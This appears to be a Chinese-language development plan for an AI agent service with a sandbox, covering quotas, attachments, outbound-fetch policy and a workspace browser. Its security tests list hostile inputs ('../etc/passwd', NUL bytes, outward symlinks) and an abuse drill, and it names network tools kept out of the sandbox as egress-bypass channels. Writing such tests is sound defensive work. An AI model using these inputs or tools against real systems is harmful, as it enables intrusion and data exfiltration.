| T13.4 | 用量与配额（开放注册的兜底闸门，§8.10）：`/usage/summary`（当前用户 + 预算余量）、per-user `daily_token_budget`（CLI 改）超限 → run failed + 事件、per-user `max_concurrent_runs`（默认 1）、**`global_hourly_tokens` 账户级熔断**（跨用户聚合，超限后所有新 run 直接 429 且发 `ERROR` 事件 + `audit_log`）、**`sandbox.max_live_containers` + LRU 空闲回收 + 超限 429** | e2e：三层上限各自的触发路径；关键用例 —— "10 个用户各自不超 per-user 预算但合计击穿 `global_hourly_tokens`" 时第 11 个 run 被拒（这条是单 key 架构的存在性测试，不许省略） | ⬜ |
| T13.5 | 稳定性：错误码表收口（种子集现有 `runner.PROCESS_RESTARTED` 与 supervisor 的 `internal_error`；两处 payload 只带**异常类名**，不带异常文本）、`event_log` retention 裁剪、`scripts/db_backup.py`（stdlib sqlite3 backup API）、优雅关闭（**把已落地的 `RunManager.drain(grace_s=…, interrupt=…)` 机制接进 `app/main.py` teardown** 并定策略：等多久、被打断的 run 算 `cancelled` 还是 `failed/interrupted`、`DrainReport.unrecorded` 非空时怎么报告；机制在本项之前不接线，因为还没有任何代码调用 `start()`）、reload 与关闭时的快照语义文档化 | 集成 + 重启演练：无悬挂 run 假状态、备份可读；关闭时 live run 全部落终态且 `unrecorded` 为空（非空则日志指名 run id，且下次开机回收接住） | ⬜ |
| T13.6 | 部署：按 §8.4 的形态 —— **service 作为宿主机进程**（`deploy/vanilla-agent.service` systemd 单元 + `uv run uvicorn --workers 1`，靠它经 `docker` CLI 驱动沙箱），`docker-compose.yml` 只含 web（+ 可选示例 MCP server 与反代）；**不出现 `/var/run/docker.sock` 挂载**。`.env.example`、`README` 快速开始、`Makefile` 全目标；web 侧只访问 service 的 HTTP 面。**部署文档必须把"要不要公网开放注册"写成显式的、需要部署者确认的一步**（`config-check` 在 `registration.open=true` 且监听非 loopback 时报 error，§8.11），并说明 `sandbox.network_mode` 三档各自的暴露面（缺省 `none`；`per_user_bridge` 是**需要显式开启的放宽**，代价 = 沙箱可达同网段内网设备，开启前要在 `docs/deploy.md` 里勾选确认） | 干净机器：`systemd` 起 service + `docker compose up` 起 web → 端到端对话；`grep -r docker.sock deploy/` 无命中；`--workers 1` 与 §12 单进程约束一致；`kill -HUP` 后配置生效且 run 不中断；公网模拟监听 + open=true 时 `config-check` 报错 | ⬜ |
| T13.7 | 安全审查：逐条核 §8（越权、symlink、SSRF、secret 泄漏、CSRF、bypass policy、**配置目录写权限演练**：以 service 身份尝试改 `config/permissions.yaml` 应失败）。r3 新增三项演练：① **无 admin 的越权面** —— 枚举所有返回数据的端点，断言不存在可用他人 id 作参数的查询（`/capabilities` 外一律按 principal 取数）；② **注册滥用演练** —— 脚本批量注册 50 账号并各起 1 个 run，验证 per-IP 限速、`max_live_containers`、`global_hourly_tokens` 三道闸门各自在预期位置拦住且错误可读；③ **网络模式演练（D8 之后的新形态）** —— 三档各跑一次，断言缺省即 `none`（不设任何 local 覆盖时容器 `getent hosts`/出网全失败）、`internal` 下出网失败、`per_user_bridge` 下跨用户仍不可达；**并跑一次"全程无网冒烟"**：在 `none` 下走完 建号→对话→read/write/grep/bash→工具审批 的完整链路，任何一步偷偷依赖网络（镜像缺工具、pip 拉包、DNS 查询）都算缺陷；同时确认 `http_fetch`（host 侧，不受容器网络模式约束）的不对称已写进文档（T6.7） | 三项演练各有可重复脚本；findings 清零或转为新 TODO | ⬜ |

### M14 附件与图片模态（r3.79 插入里程碑）

> 用户诉求（2026-12-14）：支持上传附件且附件对 agent 可用；附件中的图片**按上传先后取最多 3 张**进大模型的图片模态。两条已确认的口径：**计数 = 每回合计**（只进本次发送那条 user 消息，历史回合降级为文本行）；**能力 = 配置声明**（`provider.image_models` 名单外的模型全文本，不赌 provider 400）。完整取舍见 ADR-016。计划的挂点早已就位——`PostMessageBody.attachments`（现非空即 422）、`message_part` CHECK 含 `image`/`file`、`render_history` 的 `_file_tag` 文本化路径、前端 `transcript.ts` 的刻意忽略分支——本片逐个兑现；缺的实绩是：上传/读取通道、`submit` 的消费与 part 写入、`ModelMessage` 结构化 content、`to_chat_messages` 的 list-parts 分支、vision 名单、前端 UI。

| ID | TODO | 验证 | 状态 |
|---|---|---|---|
| T14.1 | 配置面：`settings.yaml` provider 段加 `image_models: []`，新 `attachments:` 块（`max_file_bytes` 缺省 8 MiB、`max_per_message` 缺省 8、`max_images_per_message` 缺省 3、`staged_ttl_s` 缺省 86400）→ `config/schema.py` + `ConfigSnapshot` 贯通；config-check 引用完整性：`image_models ⊆ allowed_models ∪ {model_name}`（越界 error，与"skill 引用被关工具"同族闸门）。**本片无运行时行为改动**——值只进快照。**落地**：`ProviderConfig.image_models` 的 subset 校验器与 `_default_model_is_allowed` 同扇门（引用的是 `effective_allowed_models`，None→默认模型那半自动覆盖）；新 `AttachmentsConfig` 节进 `Settings`（PositiveInt/PositiveFloat 界，0 刻意不可表达——关图片是 `image_models: []` 不是数数）；`report` 审计面带 `image_models` 与 `attachments` 段。见 [progress.md](progress.md) §2 | 单测：缺省值、越界拒绝、空名单语义（谁都不发图）；config-check fixture 一条 error 样本。**验证**：见 [progress.md](progress.md) §2 T14.1 | ✅ |
| T14.2 | `db/migrations/NNNN_attachments.sql` 新 `attachment` 表（列见 §6）+ `app/db/attachments.py`：`stage`、`consume`（staged→consumed 的 CAS，重复消费抛 Conflict——沿用 M8 的终态纪律）、`get`、`list_for_thread`、`discard_expired`。结构守卫：status 值集 == DDL CHECK == repo 常量（0001 的先例）。**落地**：`0002_attachments.sql`（DDL 内再钉一条配对 CHECK `(status='consumed') = (consumed_at IS NOT NULL)`，sha256 刻意**无 UNIQUE**——去重属 artifact store，ADR-016）；`consume` 是**单事务批量** CAS（半消费在形状上不可表示）；`stage` 收可选 `attachment_id`（落盘路径内嵌 id ⇒ 先文件后行，一个 id 一个地址）；守卫扩展见 §2 | 单测：生命周期 CAS、`(created_at,id)` 排序稳定、过期清理不误伤 consumed。**验证**：见 [progress.md](progress.md) §2 T14.2 | ✅ |
| T14.3 | 上传/读取通道：`POST /threads/{id}/attachments`（multipart 单文件；属主校验；超限具名 413；**magic bytes 嗅探**——png/jpeg/gif/webp 认 `image/*`，嗅探不中时客户端自报只在保守白名单内采信，否则 `application/octet-stream`；落盘目录=attachment_id、文件名=消毒后的 basename（供工具好用，不参与寻址）；写走 T3.5 `O_NOFOLLOW`/realpath 纪律）+ `GET /threads/{id}/attachments/{aid}`（§7 两行）。`python-multipart` 现在环境里是 mcp 的传递依赖（ADR-007），本片**转为 pyproject 直接依赖**：上传面的存续不该寄住在 MCP SDK 的依赖树上（与 cryptography 不同——那个我们不 import，这个缺了端点直接 500）。**落地**：新 `app/api/attachments.py`（流式计数 ⇒ 超限 413 `payload_too_large` 且不留行不留文件；413 是新增错误类，注册表守卫同步；先写文件后记行、任何失败路径回滚字节；id 由端点预先 mint 故 `stage(attachment_id=)` 有消费者）+ `GET`（`Content-Disposition: attachment`、`Cache-Control: private, no-cache`、缺失/越权/错配 thread 一律同一 404 形状）；`AttachmentView` 进 gen-ts（538→548 行）；写面登记表 `WRITE_ROUTES` 显式进册。见 [progress.md](progress.md) §2 | API 单测：超限、嗅探对/自报误导、跨用户 404、恶意文件名只落消毒值、GET 字节与落盘一致。**验证**：见 [progress.md](progress.md) §2 T14.3 | ✅ |
| T14.4 | staged 清理：开机 + 周期 housekeeping 调 `discard_expired`（TTL 未消费的附件文件+行；删除失败只记日志不阻塞；复用 sandbox housekeeping 的循环形状）。**不建** per-user 磁盘配额——§12 已把"部署复算磁盘预算"交下去（与 T13.4 闸门同族）。**落地**：新 `app/workspace/attachments.py`（两趟清扫：行驱动 TTL 过期 + 目录驱动对账——后者兼收崩溃窗口的孤儿目录与用户删除级联的残片，**新鲜孤儿豁免**护住"先写文件后记行"的进行中上传；discarded 行免等待重试）；repo 增进程级 `statuses_by_id()`（守卫豁免名单 +1，带理由）；布局常量 `ATTACHMENTS_DIR_NAME` 单一作者（端点改引它）；lifespan 开机同步扫一次 + 间隔循环（`max(60, min(ttl/2, 3600))`），关停先于 DB 关闭。见 [progress.md](progress.md) §2 | 单测：TTL 回收、consumed 永不删、目录残片一并回收。**验证**：见 [progress.md](progress.md) §2 T14.4 | ✅ |
| T14.5 | 消息消费：`PostMessageBody.attachments` 从 `list[dict]` 定形为 `list[{attachment_id}]`（保序=用户意图）；`RunAssembler.submit` 撤 `UnsupportedFieldError` 换成校验（存在/本 thread/staged），消费 = `consume` CAS + text 正文 part 后各写一条 `file`/`image` part（payload 见 §6）；`client_msg_id` 幂等重放路径**不消费、不重写 part**；`GET /threads/{id}/messages` 视图透出两类 part → `make gen-ts` 零漂移。`/steer` 维持不接附件（§7）。**落地**：顺序定死 **校验→append→consume**（T14.2 交下的账在此定夺：refusal 不建行、重放/duplicate-loser 在 consume 之前返回故其 ids 留 staged 由 TTL 自然过期——只有 append 成功后的 consume 才可能撞 TTL 竞争，那以 conflict 上抛、行留作记录、渲染诚实降级）；开局轮的 `ModelMessage.user(content)` 改由**行渲染**（`render_history([message])`）——纯文本逐字节不变、在世轮=自身重放自此是构造事实，T14.7 的图片规则将挂同处；`_file_tag` 认 `workdir_path`（tag 形状不变）⇒ **附件落库那一刻即以 `<file path=…>` 文本行对模型可用**，不等模态。见 [progress.md](progress.md) §2 | API 测试：正常消费写 part、重放不双写、未知/已占/跨 thread/跨用户各报具名码。**验证**：见 [progress.md](progress.md) §2 T14.5 | ✅ |
| T14.6 | 模型消息结构与 provider 层：`ModelMessage.content` 从 `str` 改为 text/image parts 序列（纯文本仍是单 text part；assistant/tool 侧不变形）；`openai_client.to_chat_messages` 加 list-parts 分支——**仅当存在 image part 才发数组**，纯 text 维持 string（钉住既有 wire fixture 不动）；图片按 Chat Completions 形状 `{"type":"image_url","image_url":{"url":"data:<media_type>;base64,..."}}`；`ScriptedModelClient.requests` 可断言 parts；`estimate_tokens` 不把 base64 计入字符数，按模块常量给每张图固定水位成本。**落地（对计划文字的成形偏离，理由见 progress §2）**：`content` **保持 `str`**，新增并列字段 `image_parts: tuple[ModelImagePart, ...]`（仅 USER 角色可携，形状检查在 `__post_init__`）——渲染器需要的恰是"一段文本 + N 张图"，而 `.content` 的几十处读者（loop/steering/估算/断言）零改动；线格式与计划一致（有图才发数组、空 text 段省略、data URL）。`IMAGE_TOKEN_COST=1024`/张进 `estimate_message_tokens`（base64 永不按字符计）。model.py 底部"无多模态"缺口注记改为"仅 user 轮图片"。见 [progress.md](progress.md) §2 | 单测：纯文本 wire 逐字节回归、混合 parts 的 JSON 形状（MockTransport fixture 钉）、ScriptedModelClient e2e 绿。**验证**：见 [progress.md](progress.md) §2 T14.6 | ✅ |
| T14.7 | `render_history` 的图片规则（ADR-016 两条口径 + 清单段的落点）：本次 user 消息的 image parts，当 `thread.model ∈ snapshot.image_models` 时按 `(created_at,id)` 取前 `max_images_per_message` 张进模态；落选的与**所有历史回合**的附件一律走既有 `_file_tag` 文本行（name/path 消毒转义，不许逃出 tag 结构）；图片字节读取失败 ⇒ 降级文本 + note 码（绝不因附件让 run 失败）。**附件清单段**：本次消息带附件即注入一段清点（逐个 name/media_type/size/workdir_path + 去向：已进模态 / 超上限未注入 / 非图片 / 读取失败降级）——进了模态的图片也在列，模型看得见像素看不见路径，清单是它调用文件工具的唯一地址来源；非 vision 模型时清单是全部附件的唯一知晓渠道。清单从 part 行现算、住在本消息的文本里（新表/新列/新消息一概不建），文案模板是渲染层的常量（逐字节可断言）。**在世开局轮与重放共用同一渲染器** ⇒ 逐字节相同（守卫用例，沿用 T4.4/T8.6 的纪律——`submit` 开局轮不许另写一条拼装路径）。**落地**：决定与渲染分居两层——`ImageDecision{attachment_id, part?, reason?}`（XOR 形状）词汇住 context.py，装配层 `_opening_image_decisions` 做全部事实判断（能力门 × 出生快照、`(created_at,id)` 选取、字节读取与超限复检），渲染器只渲染 handed decisions ⇒ context.py 零 I/O 守卫不破；`render_history` 增 `image_decisions` 键控参数（按 message id），**无 decisions 的行一律走 T4.1 文本形**——历史/steer/resume 不重挂图片成为构造事实；`_attr` 补 `<` 转义（清单/`<file>`/`<untrusted source>` 三处属性共享的防逃逸收口）。见 [progress.md](progress.md) §2 | 单测：3 张界限与上传先后序、**清单段**（超限场景逐条去向、含已进模态图片、非 vision 全列、单图单文最简形状）、文件名带引号/换行不逃出结构、多图夹文件的顺序一致性、字节缺失降级、逐字节守卫。**验证**：见 [progress.md](progress.md) §2 T14.7 | ✅ |
| T14.8 | 前端：Composer 附件入口（选择 + 拖拽；即选即传，chip 显示 uploading/ok/error、可移除；发送携带消费 ids、成功即清空；上传中不许发空正文）；`transcript.ts`/`MessageRow.tsx` 把忽略 `image`/`file` 的分支换成真渲染（缩略图走 GET 端点带 cookie，非图片文件卡显示 name/size）；api.ts 以 `make gen-ts` 再生成，`tsc --noEmit` + vitest（reducer/转录）。**落地**：`api.ts` 增 `uploadAttachment`（XHR——fetch 无上传进度；CSRF 头/envelope 解析与 `requestJson` 同款）与 `attachmentUrl`；`useChat` 增 `upload`（bare `/chat` 先建 thread）与 `send(content, attachments)`（steer 分支永不携带，§7）；Composer chips（**error chip 阻塞发送**——静默漏附件等于替用户改稿）、拖拽即传、`key=threadId` 换会话即重置；转录 `PlainItem.attachments` 从 part payload 窄化读取（旧行渲染成瘦 chip 而非抛错）。gen-ts 零漂移（550 行，`AttachmentRef`/`AttachmentView` 自 T14.5/T14.3 已在册）。见 [progress.md](progress.md) §2 | 单测 + 手动：传 2 图 1 文 → 发送 → 转录渲染，刷新后一致。**验证**：见 [progress.md](progress.md) §2 T14.8（手动项留用户复跑） | ✅ |
| T14.9 | e2e 与文档：脚本化 provider 全链路（建 thread → 上传 2 图 1 文 → 发消息 → 断言请求含 2 image parts + 附件清单段（3 项各标去向）→ 模型 `read_file` 读附件路径字节相符 → 终态）；`docs/architecture.md` 补附件生命周期一节、`config/README.md` 补 `image_models`/`attachments` 说明、§6/§7 与实现若有偏差回改本文件。**落地**：`test_api_attachments_e2e.py` 自带 config 树（出厂副本 + `image_models` 翻开——出厂姿态本身有 `test_shipped_config` 钉着，测试不许背后改部署）；同 run 内图片随每一轮请求持续在场（无状态 API 的题中之义），跨 run 的"历史不重挂"由**第二次 submit** 在同一 e2e 里真 HTTP 证明；偏差回改一处：§7 上传响应补 `thread_id` 第六键。architecture §5 附件生命周期 + §7 三行、`config/README.md` settings 行与"给模型开图片模态"改动清单行 | `make test` 全绿；e2e 用例落 `service/tests`；提交前按 §Documentation privacy 清单 grep 隐私。**验证**：见 [progress.md](progress.md) §2 T14.9 | ✅ |

依赖次序：T14.1 → T14.2 → T14.3 → T14.4（存储面）与 T14.5 → T14.6 → T14.7（模型面），T14.8/T14.9 收尾。每项单独审批，一次只做一项。

### M15 出网策略改造（r3.96 插入里程碑，ADR-017）

> 用户诉求（2026-12-18）：`allowed_domains` 逐站维护不现实，只放几站又让 `http_fetch` 形同虚设；询问过"全球信任域名名单"——不存在这种东西（热度名单≠信任，且经任一在册域的查询参数即可外泄）。定案走"默认询问 + 名单免卡"：安全边界交给**每跳地址检查 + 人工审批卡 + connection pinning**，名单只承担"哪些站不必每次问"的便利性。完整取舍见 ADR-017；`unlisted` 缺省 `ask` 为用户明示，旧姿态经 `unlisted: deny` 一键可退。

| ID | TODO | 验证 | 状态 |
|---|---|---|---|
| T15.1 | **Connection pinning**：`net.py` 把校验过的解析结果**钉进连接**——`getaddrinfo` 检查（步骤 4）之后不再让 OS 二次解析（自建 `httpx` transport/网络后端：连已验证 IP，SNI/Host/authority 保持原域名；重定向每跳重新解析+重新钉）。语义零改动：五层门次序、拒绝码、文案原样；只把 docstring 承认的残差（"check 与连接之间重新解析"）变成构造事实上的不可能。**这是 T15.2 翻缺省的前置**：残差过去"有界"靠的就是名单本身。IPv4/IPv6、解析为空、连接失败沿用现有 fault 形状。**落地**：无新 transport 层——`_authorize` 改回「(URL, host, 已验证地址元组)」，`_pinned_request` 把请求 URL 改写为已验证 IP 字面量、原名随 `Host` 头与 httpcore 的 `sni_hostname` 扩展走线（SNI/证书校验/虚拟主机三处仍是域名）；连接期失败（ConnectError/ConnectTimeout）按解析序走下一地址（保住 anyio 原有的多地址回退），**连接建立后**的失败不重试（一次请求只被一台服务器看见）；重定向 join 仍对未钉 URL——相对 Location 解析在站名上 | 单测：`TestPinning` 7 例（钉后传输层所见=IP+头+扩展、rebinding 构造性不可能（一跳一次解析）、多地址回退、全拒落既有 transport 文案、post-connect 不重试、IPv6 字面量、IP 字面量 URL 恒等钉、每跳重解析重钉）；既有 `test_tools_net.py` 全套回归；**docker 真网** `test_tools_net_e2e.py` 全绿（真 DNS+真 TLS）。**验证**：见 [progress.md](progress.md) §2 T15.1 | ✅ |
| T15.2 | 门形翻转：`HttpFetchToolEntry` 新增 `unlisted: Literal["deny","ask"] = "ask"` 与 `denied_domains: list[DomainStr] = []`；`_authorize` 次序改为 **denied 硬拒 → scheme/地址每跳检查（保留，名单不赦免）→ allowed 命中=免卡 → 未列走 `unlisted` 分支**（ask：放行到权限层，吃既有 `read_only=False` 的 ask 卡，target=host；deny：现有硬拒文案）。**免卡的实现落在权限层**：装配期把每个 allowed_domains 条目合成内部 allow 规则（provenance 标 `tools.yaml:http_fetch.allowed_domains`，deny/ask 规则与 mode 优先级恒高于合成规则；session grant 机制复用，批一次同 host 免问）。工具描述（模型可见文本）改口。**落地**：投影是纯函数 `schema.http_fetch_scope_rules(entry)`（wildcard 条目展成 apex+suffix 两条，denied 在前，per-knob 去重，PermissionRule 构造即过语法门）；`PermissionEngine.__init__` 每 run 算一次并盖 `config/tools.yaml:http_fetch.<knob>#i` provenance，evaluate 时拼在操作者规则**之后**（同效果打平时操作者行先报）；合成规则**不进** `snapshot.permissions.rules`——prompt/CLI 渲染的仍是操作者名单（§13-D6）。handler 侧：`_Policy` 增 `denied_domains`/`unlisted_asks`，`_authorize` 每跳先查硬名单再查免卡名单，`unlisted: deny` 保旧文案，空名单+deny 才走 "configured off" 短路；schema 默认 `ask`。**已知中间态**：shipped `tools.yaml` 注释仍写 deny-all、config-check 无新告警——T15.3 收口 | schema 单测（缺省/值集/坏 DomainStr/投影形状与去重）；引擎 10 例（免卡+provenance、wildcard 双形状+lookalike 仍问、未列 ask+grant 链二次免卡·换 host 仍问、denied 压操作者 allow、denied 在 bypass 下仍拒、操作者 ask 压合成 allow 且报操作者行、plan floor 仍拒在册域、deny 姿态引擎决策不变、发布名单不污染、投影对他工具惰性）；`test_tools_net.py` deny 姿态显式化 + ask 三例（空名单不再短路、未列到达门上方、denied 压 allow）+ 重定向落 denied 域逐跳拒；描述锚点改 approval/deny-listed/re-checked。**验证**：见 [progress.md](progress.md) §2 T15.2 | ✅ |
| T15.3 | 配置面与门：`config/tools.yaml` 注释块重写（空名单+缺省 ask = "都能问、每站一次卡"；`deny` 档用法；`denied_domains` 例）；`config-check` 新 warning：`unlisted: ask` 且 `LISTEN_ADDR` 非 loopback（§8.11 同族——出网卡是人工闸，公网部署别批成肌肉记忆）；`config/README.md` http_fetch 行改口径；`docs/sandbox.md` §7 的"allowlist 只管本工具"不对称说明随之改。**落地**：`_fetch_egress_issues`（check.py，§8.11 listen gate 的姊妹门，warning 级；三出口各自消音——deny 档/工具关/loopback，`LISTEN_ADDR` 未声明不猜也不重复报，registration 那条已就同一缺失提醒过一次）；tools.yaml 注释重写为"免卡名单/unlisted/denied_domains/钉连"四段；README 两条 posture 行 + 规则语法注改口；sandbox.md 第 6 节（计划原写 §7，实际不对称节是 §6）整段重写为 ADR-017 门形、控制点由 6 条扩到 8 条、rebinding 残差段改记"已关闭（T15.1）"、新增"可见性闸"条 | config-check 新 warning 用例（`test_fetch_egress_ask_gate_warns_only_on_public_bind`，公网×ask 恰 1 条 warning + 三出口全静默 + 未声明静默）；`make config-check` 三态实测（unset=2w / public=1e+2w / loopback=1w）；README/注释/sandbox 过隐私 grep（无 host 事实、无本机拓扑） | ✅ |
| T15.4 | 收口：`test_tools_net.py` 涉"名单准入"的用例改按免卡语义（`deny` 模式保留全套硬拒回归）；`net.py` 模块 docstring 重写威胁模型段（残差条目移"已关闭"）；§13.2-12 关闭记录、§12 风险表"抓取内容操纵工具"行与 §8.5 第 5 条同步改口；`make test`/`make lint` 全绿。**落地**：前两项已在 T15.1/T15.2 兑现（此处只核对不留尾巴）；本片完成文档同步五处+——plan §8.4③/§8.5⑤/§5 注/§12 两行、architecture 配置表行/威胁模型/injection 加固三处、skills.md 评审清单第 6 条、`net.py` 头部段（roster≠reach 的新表述）与 `builtin/__init__.py` 指针——并修掉两处 **`docs/sandbox.md §7` 误指（实为 §6，plan 与代码注释各一处）**。两态漂移探针：出厂树改 `unlisted: deny`+denied 条目 ⇒ 全仓绿且公网 config-check 出网告警按预期消音；改回 ask+填名单（`*.` 条目须 YAML 引号——flow 序列裸 `*` 是 alias，装载器正确报为 syntax error）⇒ shipped/check/net/engine 四套绿 | 全仓 hermetic `make test` 绿（3222）、`make lint` 全绿、doc 隐私 grep 过；M15 收官 | ✅ |

依赖次序：T15.1（pinning，前置）→ T15.2（门形）→ T15.3/T15.4。每项单独审批，一次只做一项。

### M16 沙箱镜像工具链扩容（r3.101 插入里程碑）

> 用户诉求（2026-12-18）：初始镜像只有极简 CLI + requests/httpx，agent 处理数据/
> 文档/图片类任务处处碰壁；要求扩容 bash 工具与 Python 包（科学栈、Excel、图像等）。
> 这是对 T6.3 时"宁缺勿滥"基线（排除科学栈/curl/wget）的**显式决策翻转**——原则保留、
> 判定标准改变。范围审过的要点：`yq` 用 mikefarah Go 版（apt 同名包是另一方言）、
> opencv 用 headless + `libglib2.0-0t64`（trixie 包名）、网络诊断类（nc/dnsutils/
> iproute2）**刻意不收**——放宽网络档下它们是绕过 ADR-017 `http_fetch` 门形的裸 socket
> 通道；mirror ARG 的默认值烘焙进 Dockerfile（裸 build 即完整），"未传=上游"的旧语义
> 随之下线，强制上游改为显式空串覆盖。逐包取舍与体量注记住在 `docs/sandbox.md` §2 与
> `sandbox/image/requirements.txt` 注释，不在本表重复。

| ID | TODO | 验证 | 状态 |
|---|---|---|---|
| T16.1 | 镜像扩容 + 合同同步：`sandbox/image/Dockerfile` apt 段重写（curl/wget、xz/zip/unzip/file/tree/less/patch/procps/sqlite3、poppler-utils、pandoc、ffmpeg、fonts-noto-cjk、libglib2.0-0t64；保留 fd-find/ripgrep 契约锚点）+ yq Go 版钉 `v4.55.1` 双架构 SHA-256（对官方多哈希账本的 SHA-256 列做过实测核验）；新 `sandbox/image/requirements.txt`（30+ 包精确钉版，逐包核实存在 py3.13 可用 wheel，体量/AGPL 注记）；`app/sandbox/build.py` 注入语义改口（未传 → Dockerfile 烘焙默认；`APT_MIRROR`/`PIP_INDEX_URL` 显式空串 → 空 build-arg 强制上游；`BASE_IMAGE` 空串视同未传）+ 失败诊断建议同步 + 单测更新；`docs/sandbox.md` §2 重写为三张表（CLI/Python/刻意不装）+ §3/§4 口径、`config/settings.yaml` 注释、`scripts/sandbox_build.py` 帮助文本；新 `tests/unit/test_sandbox_image_contract.py`（§2 ↔ Dockerfile ↔ requirements 漂移守卫，hermetic）；`tests/docker/test_sandbox_image.py` 探针矩阵扩容（新 CLI 版本探针、pip 分组 import 冒烟、zip/Excel/parquet+duckdb/PDF 写读/matplotlib Agg+CJK 像素断言的功能回路、yq 方言指纹）与构建 fixture 超时上调 | hermetic：`make test` 全绿、`make lint` 全绿（ruff/pyright/config-check/gen-ts）；合同守卫对三处真相逐一咬合。**验证**：见 [progress.md](progress.md) §2 T16.1 | ✅ |
| T16.2 | 真机验证：`make sandbox-build` 全量构建成功（apt+pip+yq 三层；验证中补 `BUILD_PROXY` 构建期 curl 代理 + 自动 `--network host`、yq 层 curl 重试/限速、`describe_build_failure` 补 yq 与 No-matching-distribution 指纹，并把个别钉版调到默认索引可解析的自洽集）；`make test-docker` 全绿（扩容后的工具链探针矩阵在 `--network none` 下逐一可跑，任何偷偷依赖网络的步骤算缺陷） | 构建实测成功（3.13GB）；`make test-docker` 全绿（用户实测；首轮 TestReconcile 2 例因先前会话残留的 label 容器占全局容量名额而红，清理后复跑绿——容量按 label 全局计数是 ADR-005 设计）。**验证**：见 [progress.md](progress.md) §2 T16.2 | ✅ |

### M17 工作区浏览页（r3.108 插入里程碑）

> 用户诉求（2026-12-23）：做一个用户可直接访问自己工作空间的页面。这正是 §7 表里
> 只有规格、从未落地的 `/workspaces/current` 一族。与用户定案的口径：**只读**
> 浏览 + 预览 + 下载 + 沙箱状态展示 + 重置，不做上传/编辑/重命名/删除，不做 SSE
> 实时刷新（手动刷新）；页面为独立顶层 `/workspace`（文件管理器式），不共享 chat
> Sidebar，与 `/chat` 互有 `<Link>` 跳转。定案要点：状态源 = 沙箱活缝（DB
> `workspace` 表今天无人写，读它=读谎言）；reset = 停容器 + 清空 workspace 文件、
> **保留顶层 `attachments/`**（ADR-016 把附件生命周期交给 housekeeper 独占，且消息
> 历史每轮重读那些字节）；`/file` 恒 `Content-Disposition: attachment` + `nosniff`
> （HTML/SVG 永不内联渲染，服务源存储型 XSS 三路全关）；预览上限 512 KiB 为代码
> 常量、超限 413 拒绝而**非截断**（半份文件是谎言）；列表按目录懒展开 + keyset
> 分页（每页 ≤200，`limit` 越界拒绝不钳制，threads 先例）；dotfiles 与
> `attachments/` 照常列出（这是用户自己的目录）；读路径 `ensure=False` 永不建目录。
> 端点全部 principal 派生路径、无 user_id 查询参；escape/缺失同一 404 形状、错误
> 文本零宿主路径（§8.6）。依赖次序：T17.1→T17.2→T17.3→…→T17.11。每项单独审批，
> 一次只做一项。

| ID | TODO | 验证 | 状态 |
|---|---|---|---|
| T17.1 | 沙箱缝扩展：`Sandbox` 协议加 `SandboxState{state, container_ref}` + `state()`/`stop()`。`state` 只读不建物、`absent` 是正常答案非错误、基底故障上抛 `SandboxDaemonError`；`stop` = stop+remove + reconcile 同款清账（`_tracked`/`_live`、网络档非 `none` 时 sweep），幂等。docker 走 `_discover`/`_stop_remove`；fake 增"容器台账" `_containers` 镜像 **release=detach、stop=death** 的 ADR-005 语义（容量闸仍数 `_live`，成文不动） | `test_sandbox_fake.py` 新 `TestStateAndStop`；`test_sandbox_docker.py` 新脚本化 CLI 编排用例（argv、状态映射、清账、sweep 门控、故障上抛）；e2e `test_state_and_stop_round_trip`（真 daemon）；协议 isinstance 守卫绿；`make test`/`make lint` 全绿。**验证**：见 [progress.md](progress.md) §2 T17.1 | ✅ |
| T17.2 | `app/workspace/media.py`：把 attachments 端点私有的图片 magic 表提为 `IMAGE_SIGNATURES`/`sniff_image_media_type`（png/jpeg/gif/webp，**无 SVG**）+ `guess_media_type`（保守扩展名表，未知→`application/octet-stream`）；`api/attachments.py` 改 import，行为逐字节不变 | attachments 既有 sniff 用例是回归网（不改断言即绿）；`make test` 全绿。**验证**：见 [progress.md](progress.md) §2 T17.2 | ✅ |
| T17.3 | `GET /workspaces/current` → `WorkspaceStateView{sandbox: disabled/absent/running/stopped/unknown, root_exists, …}`：新 `app/api/workspaces.py`（`build_workspaces_router(data_dir, get_sandbox)`，main.py attachments 块后挂载；`get_sandbox` 惰性注入按 `get_limits` 先例）；`sandbox=None`→`disabled`、`SandboxError`→`unknown`（200，不 500）；`root_exists` 不建目录；模型入 WIRE + `make gen-ts` | `tests/unit/test_api_workspaces.py`：off 模式 `disabled`、挂 FakeSandbox 后 absent→running 迁移、抛 `SandboxDaemonError` 的桩→`unknown`、访问不产生目录。**验证**：见 [progress.md](progress.md) §2 T17.3 | ✅ |
| T17.4 | `GET …/files?path=.&cursor=&limit=` → `WorkspaceFilePage{entries:[{name,path,kind,size,mtime}], next_cursor}`：包含性走 `resolve(include_root=True)`；一级 scandir、lstat 不跟随、**不含 readlink 目标**；排序 dir→symlink→file、大小写不敏感；keyset 游标（满页才给 cursor）；缺根且 `path="."`→200 空页；目录上 file/preview→400 | 单测：排序/游标全量走查恰一次/limit 422/坏 cursor 400/`../etc/passwd`·绝对路径·NUL·symlink 外指一律同一 404/跨用户不可见。**验证**：见 [progress.md](progress.md) §2 T17.4 | ✅ |
| T17.5 | `GET …/preview?path=` → `WorkspacePreview{kind: text/image/binary, media_type, text?, …}`（头 32 字节 sniff；NUL/非 UTF-8→binary；BOM 剥离；>512 KiB→**413** `payload_too_large` + `details.max_bytes`）+ `GET …/file?path=` 原始字节（`FileResponse` 恒 attachment + `nosniff` + `private, no-cache`，无 `response_model` 即跳过 codegen 守卫） | 单测：md/py 文本、png→image、二进制→binary、600 KiB→413、目录→400、缺→404；file 三件套头 + unicode filename + 字节与磁盘一致。**验证**：见 [progress.md](progress.md) §2 T17.5 | ✅ |
| T17.6 | `POST …/reset` → `WorkspaceResetView{removed_entries, container, kept:["attachments"]}`（200 恒返回、幂等）：先 `stop`（故障→`container=unknown` 且**文件清理不依赖 docker**）再纯 walker `wipe_dir_except(max_depth=64)` 清空根、保留顶层 `attachments/`；symlink 删链本身、外部目标无损；`FileNotFoundError` 忽略、`PermissionError` 计数继续；无 DB 写；`WRITE_ROUTES` 入册 | 单测：保留 attachments 字节与行（附件 GET 仍 200）、二次调用 `removed_entries=0`、外指链删后外部文件完好（决定性安全用例）、`get_sandbox()=None` 仍清文件报 `disabled`、缺根 no-op、无 CSRF 头→403；（可选）docker-gated 一轮真容器（并入 T17.11 的 `make test-docker`）。**验证**：见 [progress.md](progress.md) §2 T17.6 | ✅ |
